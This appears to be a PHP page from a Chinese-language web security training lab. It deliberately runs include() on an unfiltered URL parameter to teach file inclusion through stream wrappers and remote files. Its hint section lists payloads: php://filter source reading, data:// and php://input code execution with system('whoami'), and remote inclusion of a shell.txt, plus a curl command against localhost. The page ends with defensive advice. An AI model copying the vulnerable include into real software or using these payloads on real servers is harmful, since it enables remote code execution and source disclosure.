<?php
/**
 * 文件包含 · Level 4：伪协议与远程包含
 * 场景：include($_GET['url']) 什么都没过滤，连协议和域名都能填
 */

declare(strict_types=1);

require __DIR__ . '/../config.php';

$url         = (string) ($_GET['url'] ?? '');
$target      = $url !== '' ? $url : 'pages/about.php';
$allowUrlInc = (bool) ini_get('allow_url_include');

lab_header('文件包含 · Level 4：伪协议与远程包含', '场景：include($_GET["url"])，连协议和域名都交给用户');
?>

<section class="card">
  <h2>漏洞代码</h2>
<pre class="code">include $_GET['url'];   // ← 路径、协议、域名全部可控</pre>
  <p class="meta">
    当前环境：<code>allow_url_include=<?= $allowUrlInc ? 'On' : 'Off' ?></code> ·
    开启方法：小皮面板 → PHP 设置 → <code>allow_url_include=On</code>，重启 PHP 后生效。
  </p>
</section>

<section class="card">
  <h2>功能入口</h2>
  <form method="get" class="form">
    <label for="url">要包含的地址 / 封装器</label>
    <div class="row">
      <input id="url" type="text" name="url" value="<?= h($url) ?>" placeholder="pages/help.php" autocomplete="off">
      <button type="submit">加载</button>
    </div>
  </form>
  <p class="meta">试试点这几个：<a href="?url=pages/help.php"><code>pages/help.php</code></a> ·
    <a href="?url=<?= h(urlencode('php://filter/convert.base64-encode/resource=../config.php')) ?>"><code>php://filter/...</code></a></p>
</section>

<?php
// ---------------- 到这里才开始执行 include ----------------
$output = '';
$error  = '';

ob_start();
try {
    // ================== 漏洞点 ==================
    // 1) php://filter —— 本地流封装器，可读源码（不依赖 allow_url_include）
    // 2) data:// 、php://input —— 代码不落盘，直接从请求里执行，
    //    但受 allow_url_include 限制，默认 Off
    // 3) http:// —— 远程包含，同样受 allow_url_include 限制
    // ============================================
    $ok     = @include $target;
    $output = (string) ob_get_clean();

    if ($ok === false && $url !== '') {
        $error = 'include 失败：' . $target;
        if (!$allowUrlInc && preg_match('#^(data|php|http|ftp)://#i', $url) === 1) {
            $error .= ' —— 当前 allow_url_include=Off，这类封装器被禁用（php://filter 例外）';
        }
    }
} catch (Throwable $e) {
    ob_end_clean();
    $error = get_class($e) . ': ' . $e->getMessage();
}

if ($url !== '') {
    lab_log('LFI-L4', $target, $output !== '' ? $output : $error);
}
?>

<section class="card">
  <h2>包含结果</h2>
  <?php if ($error !== ''): ?>
  <p class="err"><?= h($error) ?></p>
  <?php endif; ?>
  <pre class="out"><?= h($output === '' ? '（无输出）' : $output) ?></pre>
</section>

<?php
lab_hint(
    '<table class="tbl">'
    . '<tr><th style="width:150px">封装器</th><th>payload</th><th>条件</th></tr>'
    . '<tr><td>php://filter</td><td><code>php://filter/convert.base64-encode/resource=../config.php</code></td>'
    . '<td>本机可用，不需要 allow_url_include；读出来的 base64 解码即源码</td></tr>'
    . '<tr><td>data://</td><td><code>data://text/plain,&lt;?php system(\'whoami\');?&gt;</code></td>'
    . '<td>需要 <code>allow_url_include=On</code></td></tr>'
    . '<tr><td>php://input</td><td><code>php://input</code></td>'
    . '<td>需要 <code>allow_url_include=On</code>，POST body 里写 PHP 代码</td></tr>'
    . '<tr><td>远程文件</td><td><code>http://你的主机/shell.txt</code></td>'
    . '<td>需要 <code>allow_url_include=On</code>，且服务器能出网</td></tr>'
    . '</table>'
    . '<p><code>data://</code> 与 <code>php://input</code> 的好处是<strong>不落盘</strong>：不留上传记录、不占目录权限，'
    . '日志里只有一条 URL。这也是为什么生产环境必须保持 <code>allow_url_include=Off</code>。</p>'
    . '<p>用 curl 演示 <code>php://input</code>（开启 allow_url_include 后）：</p>'
    . '<pre class="code">curl -X POST --data "&lt;?php system(\'whoami\');?&gt;" "http://127.0.0.1:8099/lfi/lfi-level4.php?url=php://input"</pre>'
);
?>

<section class="card">
  <h2>思考</h2>
  <p class="sub" style="margin-bottom:0">
    三层防线，缺一不可：<code>allow_url_include=Off</code>（挡远程与 data://）、
    <code>open_basedir</code>（限制本地能读到哪）、
    以及最根本的<strong>不把用户输入当路径</strong>（白名单映射）。
  </p>
</section>

<?php lab_footer(); ?>
